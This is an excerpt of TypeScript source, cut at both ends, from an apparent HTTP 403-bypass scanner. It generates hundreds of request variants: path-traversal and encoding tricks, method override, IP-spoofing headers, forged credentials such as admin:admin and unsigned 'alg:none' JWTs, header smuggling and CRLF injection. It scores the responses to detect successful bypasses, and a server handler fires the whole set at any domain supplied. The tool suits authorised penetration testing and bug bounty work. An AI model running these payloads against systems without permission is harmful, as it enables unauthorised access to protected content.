            const ch = file[i];
            if (!/[a-zA-Z]/.test(ch)) continue;
            const flipped = file.slice(0, i)
                + (ch === ch.toLowerCase() ? ch.toUpperCase() : ch.toLowerCase())
                + file.slice(i + 1);
            add('Case Flipping', `Case flip: ${flipped}`, {
                url: origin,
                pathOverride: withPath(`${dir}${flipped}`),
                priority: 3,
            });
        }
    }

    // ═══════════════════════════════════════════
    // 4e. BUG-BOUNTY TIPS (real-world reported bypasses)
    // ═══════════════════════════════════════════
    const bugBountyPaths = [
        `/${p.replace(/^\//, '')}/.randomstring`,
        `/${p.replace(/^\//, '')}..;/`,
        `/${p.replace(/^\//, '')}..;`,
        `/.;/${p.replace(/^\//, '')}`,
        `/.;/${p.replace(/^\//, '')}/.;/`,
        `/;foo=bar/${p.replace(/^\//, '')}`,
        `/%ef%bc%8f${p.replace(/^\//, '')}`,
        `/%ef%bc%8f${p.replace(/^\//, '')}/.`,
        `/%2e/${p.replace(/^\//, '')}`,
        `//${p.replace(/^\//, '')}//`,
        `/./${p.replace(/^\//, '')}/./`,
    ];
    for (const path of bugBountyPaths) {
        add('Bug Bounty Tips', `Tip: ${path}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 1,
        });
    }

    // ═══════════════════════════════════════════
    // 5. UNICODE NORMALIZATION
    // ═══════════════════════════════════════════
    const unicodeVariants = [
        { name: 'Full-width slash ／', path: p.replace(/\//g, '\uFF0F') },
        { name: 'Full-width dot ．', path: p.replace(/\./g, '\uFF0E') },
        { name: 'Full-width slash encoded', path: p.replace(/\//g, '%ef%bc%8f') },
        { name: 'Overlong / (%c0%af)', path: p.replace(/\//g, '%c0%af') },
        { name: 'Overlong / (%e0%80%af)', path: p.replace(/\//g, '%e0%80%af') },
        { name: 'Overlong . (%c0%ae)', path: `${dir}%c0%ae%c0%ae/${file}` },
        { name: 'Full-width slash + traversal', path: `${p}/%ef%bc%8f..%ef%bc%8f` },
    ];
    for (const variant of unicodeVariants) {
        add('Unicode Normalization', `Unicode: ${variant.name}`, {
            url: origin,
            pathOverride: withPath(variant.path),
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 6. SUB-PATH FUZZING
    // ═══════════════════════════════════════════
    const subPaths = [
        'index', 'login', 'dashboard', 'config', 'settings', 'api',
        'index.html', 'index.php', 'index.jsp', 'default.asp',
        '.', '..', 'home', 'main', 'portal', 'panel', 'console',
    ];
    for (const sub of subPaths) {
        add('Sub-path Fuzzing', `Sub-path: ${p}/${sub}`, {
            url: origin,
            pathOverride: withPath(`${p}/${sub}`),
            priority: 3,
        });
    }

    // ═══════════════════════════════════════════
    // 7. HTTP METHODS & METHOD OVERRIDE
    // ═══════════════════════════════════════════
    const methods = [
        'GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'TRACK', 'CONNECT',
        'PROPFIND', 'PROPPATCH', 'MKCOL', 'COPY', 'MOVE', 'LOCK', 'UNLOCK', 'REPORT', 'SEARCH',
        'PURGE', 'ACL', 'VERSION-CONTROL', 'CHECKIN', 'CHECKOUT', 'MERGE', 'MKACTIVITY',
        'MKCALENDAR', 'ORDERPATCH', 'BIND', 'LINK', 'UNLINK', 'QUERY',
    ];
    const highValueMethods = ['POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'CONNECT'];
    for (const method of methods) {
        add('HTTP Method', `Method: ${method}`, {
            url: baseTarget,
            method,
            body: ['POST', 'PUT', 'PATCH'].includes(method) ? '' : undefined,
            priority: highValueMethods.includes(method) ? 1 : 2,
        });
    }

    const overrideHeaders = ['X-HTTP-Method-Override', 'X-HTTP-Method', 'X-Method-Override', 'X-Original-Method', 'X-Forwarded-Method'];
    for (const header of overrideHeaders) {
        for (const value of ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'CONNECT']) {
            add('Method Override', `${header}: ${value}`, {
                url: baseTarget,
                headers: { [header]: value },
                priority: 1,
            });
        }
    }

    add('Method Override', 'POST + X-HTTP-Method-Override: GET', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'X-HTTP-Method-Override': 'GET', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });
    add('Method Override', 'POST + X-Method-Override: GET', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'X-Method-Override': 'GET', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 8. PROTOCOL VERSIONS & REQUEST SHAPE
    // ═══════════════════════════════════════════
    add('Protocol', 'HTTP/1.0 GET', { url: baseTarget, httpVersion: '1.0', priority: 1 });
    add('Protocol', 'HTTP/1.0 POST', { url: baseTarget, method: 'POST', httpVersion: '1.0', body: '', priority: 1 });
    add('Protocol', 'HTTP/1.0 GET (no Host)', { url: baseTarget, httpVersion: '1.0', omitHost: true, priority: 1 });
    add('Protocol', 'HTTP/1.1 GET (no Host)', { url: baseTarget, omitHost: true, priority: 1 });
    add('Protocol', 'CONNECT target path', { url: baseTarget, method: 'CONNECT', priority: 1 });
    add('Protocol', 'POST Content-Length: 0', {
        url: baseTarget,
        method: 'POST',
        body: '',
        headers: { 'Content-Length': '0', 'Content-Type': 'application/x-www-form-urlencoded' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 9. USER-AGENT FUZZING
    // ═══════════════════════════════════════════
    const agents = [
        { name: 'Googlebot', ua: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' },
        { name: 'Bingbot', ua: 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)' },
        { name: 'curl', ua: 'curl/8.5.0' },
        { name: 'wget', ua: 'Wget/1.21.4' },
        { name: 'Mobile Safari', ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1' },
        { name: 'Empty UA', ua: '' },
        { name: 'FacebookBot', ua: 'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)' },
        { name: 'Twitterbot', ua: 'Twitterbot/1.0' },
        { name: 'LinkedInBot', ua: 'LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)' },
        { name: 'Slackbot', ua: 'Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)' },
    ];
    for (const agent of agents) {
        add('User-Agent', `UA: ${agent.name}`, {
            url: baseTarget,
            headers: { 'User-Agent': agent.ua },
            priority: agent.name === 'Googlebot' ? 1 : 2,
        });
    }

    // ═══════════════════════════════════════════
    // 10. PROTOCOL / PORT OVERRIDE HEADERS
    // ═══════════════════════════════════════════
    const protocolHeaders: Array<[string, string]> = [
        ['X-Forwarded-Proto', 'https'],
        ['X-Forwarded-Proto', 'http'],
        ['X-Forwarded-Protocol', 'https'],
        ['X-Forwarded-Scheme', 'https'],
        ['X-Url-Scheme', 'https'],
        ['Front-End-Https', 'on'],
        ['X-Forwarded-SSL', 'on'],
        ['X-Forwarded-Port', '443'],
        ['X-Forwarded-Port', '80'],
        ['X-Forwarded-Port', '8443'],
        ['Via', '1.1 127.0.0.1'],
    ];
    for (const [header, value] of protocolHeaders) {
        add('Protocol Override', `${header}: ${value}`, {
            url: baseTarget,
            headers: { [header]: value },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 11. CONTENT NEGOTIATION / WAF EVASION
    // ═══════════════════════════════════════════
    for (const accept of ['application/json', 'text/plain', 'application/xml', '*/*', 'text/html;q=0.9']) {
        add('Content Negotiation', `Accept: ${accept}`, {
            url: baseTarget,
            headers: { Accept: accept },
            priority: 2,
        });
    }

    for (const contentType of [
        'application/x-www-form-urlencoded',
        'application/json',
        'multipart/form-data; boundary=----',
        'text/xml',
        'application/octet-stream',
    ]) {
        add('WAF Evasion', `Content-Type: ${contentType} + POST`, {
            url: baseTarget,
            method: 'POST',
            body: '',
            headers: { 'Content-Type': contentType, 'Content-Length': '0' },
            priority: 3,
        });
    }

    add('WAF Evasion', 'X-Requested-With: XMLHttpRequest', {
        url: baseTarget,
        headers: { 'X-Requested-With': 'XMLHttpRequest' },
        priority: 2,
    });
    add('WAF Evasion', 'Origin: null', {
        url: baseTarget,
        headers: { Origin: 'null' },
        priority: 3,
    });
    add('WAF Evasion', 'Origin: same-origin', {
        url: baseTarget,
        headers: { Origin: origin, 'X-Requested-With': 'XMLHttpRequest' },
        priority: 3,
    });
    add('WAF Evasion', 'X-Forwarded-For: 127.0.0.1, 127.0.0.1', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1, 127.0.0.1' },
        priority: 2,
    });
    add('WAF Evasion', 'X-Forwarded-For: 127.0.0.1, 8.8.8.8', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1, 8.8.8.8' },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 12. AUTH HEADER / COOKIE FORGERY
    // ═══════════════════════════════════════════
    const authHeaders: Record<string, string>[] = [
        { Authorization: 'Basic YWRtaW46YWRtaW4=' },
        { Authorization: 'Basic YWRtaW46cGFzc3dvcmQ=' },
        { Authorization: 'Basic YWRtaW46' },
        { Authorization: 'Basic cm9vdDpyb290' },
        { Authorization: 'Bearer null' },
        { Authorization: 'Bearer undefined' },
        { Authorization: 'Bearer eyJhZG1pbiI6dHJ1ZX0=' },
        { Authorization: 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.' },
        { 'X-Auth-Token': 'admin' },
        { 'X-API-Key': 'admin' },
        { 'X-Admin': 'true' },
        { 'X-User': 'admin' },
        { 'X-Role': 'admin' },
        { 'X-Forwarded-User': 'admin' },
        { 'X-Remote-User': 'admin' },
        { 'X-Authenticated-User': 'admin' },
        { 'X-Authenticated': 'true' },
        { Cookie: 'admin=true; role=admin; is_admin=1' },
        { Cookie: 'jwt=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.' },
    ];
    for (const headers of authHeaders) {
        const label = Object.entries(headers).map(([key, value]) => `${key}: ${value}`).join(' + ');
        add('Auth Forgery', label, { url: baseTarget, headers, priority: 2 });
    }

    // ═══════════════════════════════════════════
    // 13. HEADER SMUGGLING / CONNECTION TRICKS
    // ═══════════════════════════════════════════
    add('Header Smuggling', 'Connection: X-Forwarded-For, close', {
        url: baseTarget,
        headers: { Connection: 'X-Forwarded-For, close', 'X-Forwarded-For': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: X-Real-IP, close', {
        url: baseTarget,
        headers: { Connection: 'X-Real-IP, close', 'X-Real-IP': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: X-Forwarded-Host, close', {
        url: baseTarget,
        headers: { Connection: 'X-Forwarded-Host, close', 'X-Forwarded-Host': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Connection: keep-alive', {
        url: baseTarget,
        headers: { Connection: 'keep-alive', 'X-Forwarded-For': '127.0.0.1' },
        priority: 3,
    });
    add('Header Smuggling', 'Transfer-Encoding: identity', {
        url: baseTarget,
        headers: { 'Transfer-Encoding': 'identity' },
        priority: 3,
    });
    add('Header Smuggling', 'Transfer-Encoding: chunked + empty body', {
        url: baseTarget,
        method: 'POST',
        chunked: true,
        body: '0\r\n\r\n',
        headers: { 'Transfer-Encoding': 'chunked' },
        priority: 3,
    });
    add('Header Smuggling', 'Header value CRLF injection', {
        url: baseTarget,
        headers: { 'X-Test': 'value\r\nX-Injected: 1' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 14. CACHE POISONING / CACHE BUSTING
    // ═══════════════════════════════════════════
    const stamp = Date.now();
    add('Cache Busting', `Cache-bust: ?_=${stamp}`, {
        url: `${baseTarget}${baseTarget.includes('?') ? '&' : '?'}_=${stamp}`,
        headers: { 'Cache-Control': 'no-cache', Pragma: 'no-cache' },
        priority: 2,
    });
    add('Cache Busting', `Cache-bust: ?cb=${Math.random().toString(36).slice(2)}`, {
        url: `${baseTarget}${baseTarget.includes('?') ? '&' : '?'}cb=${Math.random().toString(36).slice(2)}`,
        headers: { 'Cache-Control': 'no-store, max-age=0' },
        priority: 2,
    });
    add('Cache Busting', 'If-None-Match: "0"', {
        url: baseTarget,
        headers: { 'If-None-Match': '"0"', 'Cache-Control': 'no-cache' },
        priority: 3,
    });
    add('Cache Busting', 'If-Modified-Since: epoch', {
        url: baseTarget,
        headers: { 'If-Modified-Since': 'Thu, 01 Jan 1970 00:00:00 GMT' },
        priority: 3,
    });
    add('Cache Busting', 'X-Cache: bypass', {
        url: baseTarget,
        headers: { 'X-Cache': 'bypass', 'Cache-Control': 'no-cache' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 15. RANGE ABUSE
    // ═══════════════════════════════════════════
    for (const range of ['bytes=0-0', 'bytes=0-4096', 'bytes=0-', 'bytes=-1']) {
        add('Range Abuse', `Range: ${range}`, {
            url: baseTarget,
            headers: { Range: range },
            priority: 3,
        });
    }
    add('Range Abuse', 'If-Range: future date + Range', {
        url: baseTarget,
        headers: { 'If-Range': 'Thu, 01 Jan 2099 00:00:00 GMT', Range: 'bytes=0-' },
        priority: 3,
    });

    // ═══════════════════════════════════════════
    // 16. CRLF / PATH INJECTION
    // ═══════════════════════════════════════════
    const crlfPaths = [
        `${p}%0d%0aX-Injected:%20header`,
        `${p}%0d%0a%0d%0a<html>`,
        `${p}%0aHost:%20localhost`,
        `${p}%0d%0aContent-Length:%200`,
        `${p}%0d%0aLocation:%20/`,
        `${p}%23%0d%0a`,
    ];
    for (const path of crlfPaths) {
        add('CRLF Injection', `CRLF: ${path.slice(0, 60)}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 3,
        });
    }

    // ═══════════════════════════════════════════
    // 17. API VERSIONING / ALTERNATE ROUTES
    // ═══════════════════════════════════════════
    const alternateRoutes = [
        `/v1${p}`,
        `/v2${p}`,
        `/v3${p}`,
        `/api${p}`,
        `/api/v1${p}`,
        `/api/v2${p}`,
        `/internal${p}`,
        `/private${p}`,
        `/debug${p}`,
        `/old${p}`,
        `/new${p}`,
        `/staging${p}`,
        `/test${p}`,
        `/dev${p}`,
        `/rest${p}`,
        `/graphql${p}`,
        `${p}.bak`,
        `${p}.old`,
        `${p}.orig`,
        `${p}.save`,
        `${p}.swp`,
        `${p}~`,
        `${p}.1`,
        `${p}.2`,
        `${p}_backup`,
    ];
    for (const route of alternateRoutes) {
        add('API Versioning', `Route: ${route}`, {
            url: origin,
            pathOverride: withPath(route),
            priority: 3,
        });
    }

    // ═══════════════════════════════════════════
    // 18. MULTI-HEADER COMBINATIONS
    // ═══════════════════════════════════════════
    add('Multi-Header Combo', 'XFF + X-Real-IP + True-Client', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1', 'True-Client-IP': '127.0.0.1' },
        priority: 1,
    });
    add('Multi-Header Combo', 'XFF + X-Forwarded-Host + Referer', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1', 'X-Forwarded-Host': 'localhost', Referer: `${origin}/` },
        priority: 1,
    });
    add('Multi-Header Combo', 'All IP headers + X-Original-URL', {
        url: `${origin}/`,
        headers: {
            'X-Original-URL': cleanPath,
            'X-Forwarded-For': '127.0.0.1',
            'X-Real-IP': '127.0.0.1',
            'True-Client-IP': '127.0.0.1',
            'CF-Connecting-IP': '127.0.0.1',
        },
        priority: 1,
    });
    add('Multi-Header Combo', 'X-Rewrite-URL + XFF + Googlebot UA', {
        url: `${origin}/`,
        headers: {
            'X-Rewrite-URL': cleanPath,
            'X-Forwarded-For': '127.0.0.1',
            'User-Agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
        },
        priority: 1,
    });
    add('Multi-Header Combo', 'POST + X-Original-URL + Content-Length: 0', {
        url: `${origin}/`,
        method: 'POST',
        body: '',
        headers: { 'X-Original-URL': cleanPath, 'Content-Length': '0' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 18b. ABSOLUTE URL VALUES IN ROUTING HEADERS
    // ═══════════════════════════════════════════
    add('URL Override', `X-Original-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Original-URL': `${origin}${cleanPath}` },
        priority: 2,
    });
    add('URL Override', `X-Rewrite-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Rewrite-URL': `${origin}${cleanPath}` },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 18c. DUPLICATE HEADER LINES
    // ═══════════════════════════════════════════
    // Some front-ends trust the first occurrence and some the last. Duplicating
    // a trusted header is a real parser-differential bypass.
    add('Header Duplication', 'X-Forwarded-For duplicated (127.0.0.1 x2)', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        rawHeaders: [['X-Forwarded-For', '127.0.0.1']],
        priority: 1,
    });
    add('Header Duplication', 'X-Forwarded-For: 8.8.8.8 then 127.0.0.1', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '8.8.8.8' },
        rawHeaders: [['X-Forwarded-For', '127.0.0.1']],
        priority: 1,
    });
    add('Header Duplication', 'X-Forwarded-For: 127.0.0.1 then 8.8.8.8', {
        url: baseTarget,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        rawHeaders: [['X-Forwarded-For', '8.8.8.8']],
        priority: 1,
    });
    add('Header Duplication', 'X-Real-IP duplicated', {
        url: baseTarget,
        headers: { 'X-Real-IP': '127.0.0.1' },
        rawHeaders: [['X-Real-IP', '127.0.0.1']],
        priority: 2,
    });
    add('Header Duplication', 'Host duplicated (localhost)', {
        url: baseTarget,
        headers: { Host: 'localhost' },
        rawHeaders: [['Host', 'localhost']],
        priority: 2,
    });
    add('Header Duplication', 'X-Original-URL duplicated', {
        url: `${origin}/`,
        headers: { 'X-Original-URL': cleanPath },
        rawHeaders: [['X-Original-URL', cleanPath]],
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 18d. ABSOLUTE-FORM REQUEST TARGET
    // ═══════════════════════════════════════════
    add('Absolute URI', 'GET absolute-form target', {
        url: baseTarget,
        absoluteForm: true,
        priority: 1,
    });
    add('Absolute URI', 'POST absolute-form target', {
        url: baseTarget,
        method: 'POST',
        body: '',
        absoluteForm: true,
        priority: 2,
    });
    add('Absolute URI', 'GET absolute-form + X-Forwarded-For', {
        url: baseTarget,
        absoluteForm: true,
        headers: { 'X-Forwarded-For': '127.0.0.1' },
        priority: 2,
    });
    add('Absolute URI', 'OPTIONS *', {
        url: origin,
        pathOverride: '*',
        method: 'OPTIONS',
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 19. REFERER / ORIGIN SPOOFING
    // ═══════════════════════════════════════════
    add('Header Spoofing', 'Referer: same-origin admin', {
        url: baseTarget,
        headers: { Referer: `${origin}/admin` },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: same-origin root', {
        url: baseTarget,
        headers: { Referer: `${origin}/` },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: localhost', {
        url: baseTarget,
        headers: { Referer: 'http://localhost/' },
        priority: 2,
    });
    add('Header Spoofing', 'Referer: same-origin target', {
        url: baseTarget,
        headers: { Referer: baseTarget },
        priority: 2,
    });

    return tests;
}

// ──────────────────────────────────────────
// RESPONSE EVALUATION
// ──────────────────────────────────────────
interface EvaluationContext {
    baseline: BaselineInfo;
    homepage: BaselineInfo | null;
    notFound: BaselineInfo | null;
    authPage: BaselineInfo | null;
    targetUrl: string;
    origStatus: number;
    request: (url: string, options?: RawRequestOptions) => Promise<RawResponse | null>;
}

interface Evaluation {
    success: boolean;
    kind: 'bypass' | 'partial';
    confidence: Confidence;
    evidence: string;
    isWaf: boolean;
    title: string;
}

async function evaluateResponse(response: RawResponse, test: TestCase, context: EvaluationContext): Promise<Evaluation | null> {
    const waf = detectWaf(response.body, response.headers, response.status);
    const text = visibleText(response.body).toLowerCase();
    const title = parseTitle(response.body);

    const similarityToTarget = bodySimilarity(response.body, context.baseline);
    const similarityToHomepage = context.homepage ? bodySimilarity(response.body, context.homepage) : 0;
    const similarityToNotFound = context.notFound ? bodySimilarity(response.body, context.notFound) : 0;
    const similarityToAuth = context.authPage ? bodySimilarity(response.body, context.authPage) : 0;

    if (response.status >= 500) return null;

    // Same status and effectively the same page as the original 403.
    if (response.status === context.baseline.status &&
        similarityToTarget >= 92 &&
        Math.abs(response.body.length - context.baseline.length) < Math.max(32, context.baseline.length * 0.02)) {
        return null;
    }

    if (response.status >= 200 && response.status < 300) {
        if (waf.isWaf) return null;
        if (similarityToTarget >= 88) return null;
        if (similarityToHomepage >= 85) return null;
        if (similarityToNotFound >= 85) return null;
        if (similarityToAuth >= 85) return null;
        if (response.body.length < 12) return null;

        // A 200 login form is an authentication wall, not access to the
        // protected content. Report it as partial so it cannot inflate the
        // bypass count.
        if (looksLikeLoginPage(response.body)) {
            return {
                success: false,
                kind: 'partial',
                confidence: 'low',
                evidence: `HTTP 200 login form reached (auth wall, not protected content) | Title: "${title || 'N/A'}"`,
                isWaf: false,
                title,
            };
        }

        // JSON/XML error envelopes served with HTTP 200 are still errors.
        if (/^\s*[\[{]/.test(response.body) &&
            response.body.length < 4000 &&
            /"(?:error|errors|message|detail|statusCode|status)"\s*:\s*(?:"?(?:forbidden|unauthori[sz]ed|access denied|permission denied|not found|authentication required|error)"?|true|\{)/i.test(response.body)) {
            return null;
        }

        if (looksLikeErrorPage(response.body, text)) return null;
        if (looksLikeDefaultPage(text)) return null;

        return {
            success: true,
            kind: 'bypass',
            confidence: confidenceFor200(response, context.baseline, similarityToTarget),
            evidence: `HTTP 200 (${response.body.length}B) | Title: "${title || 'N/A'}" | Similarity: target ${similarityToTarget}%` +
                (similarityToNotFound ? `, 404-page ${similarityToNotFound}%` : ''),
            isWaf: false,
            title,
        };
    }

    if (response.status >= 300 && response.status < 400) {
        if (!response.location) return null;

        if (/(login|signin|sign-in|signout|logout|auth|oauth|sso|error|denied|forbidden|not[-_ ]?found|404)/i.test(response.location)) {
            return null;
        }

        let destination: URL;
        try {
            destination = new URL(response.location, test.url);
        } catch {
            return null;
        }

        // Do not treat an external redirect (SSO, marketing site, etc.) as a bypass.
        if (destination.origin !== new URL(test.url).origin) return null;
        if (destination.pathname === '/' || destination.pathname === '') return null;

        const destinationResponse = await context.request(destination.toString(), { method: 'GET', timeoutMs: 4000 });

        if (destinationResponse) {
            if (destinationResponse.status >= 500) return null;

            if (destinationResponse.status >= 200 && destinationResponse.status < 300) {
                const destToTarget = bodySimilarity(destinationResponse.body, context.baseline);
                const destToHomepage = context.homepage ? bodySimilarity(destinationResponse.body, context.homepage) : 0;
                const destToNotFound = context.notFound ? bodySimilarity(destinationResponse.body, context.notFound) : 0;
                const destToAuth = context.authPage ? bodySimilarity(destinationResponse.body, context.authPage) : 0;

                if (destToTarget >= 88 || destToHomepage >= 85 || destToNotFound >= 85 || destToAuth >= 85) return null;
                if (destinationResponse.body.length < 12) return null;

                const destinationTitle = parseTitle(destinationResponse.body);

                if (looksLikeLoginPage(destinationResponse.body)) {
                    return {
                        success: false,
                        kind: 'partial',
                        confidence: 'low',
                        evidence: `Redirect ${response.status} → ${response.location} → login form (auth wall)`,
                        isWaf: false,
                        title: destinationTitle,
                    };
                }

                return {
                    success: true,
                    kind: 'bypass',
                    confidence: destinationResponse.body.length > 500 && destinationTitle !== context.baseline.title ? 'high' : 'medium',
                    evidence: `Redirect ${response.status} → ${response.location} → HTTP 200 (${destinationResponse.body.length}B) | Title: "${destinationTitle || 'N/A'}"`,
                    isWaf: false,
                    title: destinationTitle,
                };
            }

            if (destinationResponse.status === 401) {
                return {
                    success: false,
                    kind: 'partial',
                    confidence: 'low',
                    evidence: `Redirect ${response.status} → ${response.location} → 401 (auth required; endpoint reachable)`,
                    isWaf: false,
                    title,
                };
            }

            if (destinationResponse.status === 403 || destinationResponse.status === context.baseline.status) {
                return null;
            }

            return {
                success: false,
                kind: 'partial',
                confidence: 'low',
                evidence: `Redirect ${response.status} → ${response.location} → HTTP ${destinationResponse.status}`,
                isWaf: false,
                title,
            };
        }

        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Redirect ${response.status} → ${response.location} (destination not verified)`,
            isWaf: false,
            title,
        };
    }

    if (response.status === 401) {
        return {
            success: false,
            kind: 'partial',
            confidence: 'medium',
            evidence: `Status changed: ${context.origStatus} → 401 (Authentication Required — endpoint exists)`,
            isWaf: waf.isWaf,
            title,
        };
    }

    if (response.status === 405) {
        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Status changed: ${context.origStatus} → 405 (Method Not Allowed — endpoint exists)`,
            isWaf: waf.isWaf,
            title,
        };
    }

    if (response.status === 400 && test.method !== 'GET') {
        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Status changed: ${context.origStatus} → 400 for ${test.method}`,
            isWaf: waf.isWaf,
            title,
        };
    }

    return null;
}

// ──────────────────────────────────────────
// MAIN HANDLER
// ──────────────────────────────────────────
export const handler = async (req: Request): Promise<Response> => {
    if (req.method === 'OPTIONS') return new Response(null, { headers: corsHeaders });

    try {
        const body = await req.json().catch(() => ({}));
        const {
            domain,
            targetPath,
            originalStatus,
            mode = 'balanced',
            concurrency = 24,
            timeoutMs = 5000,
            deadlineMs = 45000,
            categories,
        } = body || {};

        if (!domain || !targetPath) {
            return new Response(
                JSON.stringify({ error: 'Domain and targetPath required' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        if (!['fast', 'balanced', 'deep'].includes(mode)) {
            return new Response(
                JSON.stringify({ error: 'mode must be fast, balanced, or deep' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        const rawDomain = String(domain).trim();
        const domainWithProtocol = /^https?:\/\//i.test(rawDomain) ? rawDomain : `https://${rawDomain}`;

        let origin: string;
        let pathname: string;
        let search: string;
        let cleanPath: string;

        try {
            const domainUrl = new URL(domainWithProtocol);
            const targetUrl = /^https?:\/\//i.test(String(targetPath))
                ? new URL(String(targetPath))
                : new URL(String(targetPath).startsWith('/') ? String(targetPath) : `/${targetPath}`, domainUrl.origin);

            origin = targetUrl.origin;
            pathname = targetUrl.pathname || '/';
            search = targetUrl.search || '';
            cleanPath = `${pathname}${search}`;
        } catch {
            return new Response(
                JSON.stringify({ error: 'Invalid target domain or path' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        const targetUrlString = `${origin}${cleanPath}`;
        const requestedStatus = Number(originalStatus) || 403;

        // ── SSE STREAMING SETUP ──
        const encoder = new TextEncoder();
        const stream = new ReadableStream({
            async start(controller) {
                const send = (event: string, data: any) => {
                    controller.enqueue(encoder.encode(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`));
                };

                try {
                    send('progress', { phase: 'baseline', message: 'Establishing baseline...', tested: 0, total: 0 });

                    // ── BASELINE: target ──
                    const baselineResponse = await rawHTTPRequest(targetUrlString, {
                        method: 'GET',
                        timeoutMs,
                    });

                    const originalStatusResolved = baselineResponse?.status || requestedStatus;
                    const baseline: BaselineInfo = baselineResponse
                        ? makeBaseline(baselineResponse)
                        : { status: requestedStatus, length: 0, title: '', body: '', textTokens: new Set<string>() };

                    // ── BASELINE: homepage ──
                    const homepageResponse = await rawHTTPRequest(`${origin}/`, { method: 'GET', timeoutMs });
                    const homepage = homepageResponse && homepageResponse.status === 200
                        ? makeBaseline(homepageResponse)
                        : null;

                    // ── BASELINE: soft-404 page ──
                    // Probe with the target's own extension and a trailing slash
                    // as well, because many servers answer 404 for one shape and
                    // a soft-404 200 for another.
                    const notFoundPath = `/authunt-not-found-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 8)}`;
                    const targetExtension = pathname.match(/\.[a-z0-9]{1,6}$/i)?.[0] || '.html';
                    const notFoundCandidates = (await Promise.all([
                        rawHTTPRequest(`${origin}${notFoundPath}`, { method: 'GET', timeoutMs }),
                        rawHTTPRequest(`${origin}${notFoundPath}${targetExtension}`, { method: 'GET', timeoutMs }),
                        rawHTTPRequest(`${origin}${notFoundPath}/`, { method: 'GET', timeoutMs }),
                    ])).filter((response): response is RawResponse => !!response);
                    const notFoundResponse = notFoundCandidates.find(response => response.status >= 200 && response.status < 300)
                        || notFoundCandidates[0]
                        || null;
                    const notFound = notFoundResponse ? makeBaseline(notFoundResponse) : null;

                    // ── BASELINE: login / auth page (if the target redirects) ──
                    let authPage: BaselineInfo | null = null;
                    if (baselineResponse && baselineResponse.status >= 300 && baselineResponse.status < 400 && baselineResponse.location) {
                        try {
                            const authUrl = new URL(baselineResponse.location, targetUrlString);
                            if (authUrl.origin === origin) {
                                const authResponse = await rawHTTPRequest(authUrl.toString(), { method: 'GET', timeoutMs });
                                if (authResponse && authResponse.status === 200) authPage = makeBaseline(authResponse);
                            }
                        } catch { /* ignore invalid redirect */ }
                    }

                    send('progress', {
                        phase: 'baseline_done',
                        message: `Baseline: HTTP ${originalStatusResolved} (${baseline.length}B)${authPage ? ' | auth page fingerprinted' : ''}`,
                        tested: 0,
                        total: 0,
                        originalStatus: originalStatusResolved,
                    });

                    // ── BUILD ARSENAL ──
                    const allTests = buildTestCases(origin, pathname, search, cleanPath);

                    const allowedPriorities: Record<string, number[]> = {
                        fast: [1],
                        balanced: [1, 2],
                        deep: [1, 2, 3],
                    };

                    const allowedCategories = Array.isArray(categories) && categories.length > 0
                        ? new Set(categories.map((category: string) => String(category).toLowerCase()))
                        : null;

                    const selectedTests = allTests
                        .filter(test => allowedPriorities[mode].includes(test.priority))
